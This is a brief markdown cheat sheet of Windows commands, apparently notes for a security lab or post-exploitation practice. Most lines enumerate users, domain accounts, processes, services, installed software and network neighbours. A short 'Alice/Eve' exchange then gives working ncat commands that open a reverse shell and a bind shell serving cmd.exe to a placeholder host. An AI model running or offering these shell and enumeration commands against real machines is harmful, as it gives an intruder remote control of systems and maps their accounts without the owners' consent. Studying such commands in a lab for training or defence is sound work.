# Commands
`ipconfig`

`net users`

`net users /DOMAIN`

`tasklist`

`tasklist /svc`

`arp -a`

`tasklist /s IP_ADDRESS`

`wmic product get name, version, installlocation`

`wmic process`

`wmic useraccount`

`systeminfo`

 Alice: `ncat -vv X.X.X.X 8080 -e cmd.exe`

Eve (Run command): `ncat -l 8080 -vv`

Alice (Type the command):  `ncat -l 8001 -e cmd.exe -v`

Eve (Type the command): `ncat X.X.X.X 8001`

`ipconfig /all`


















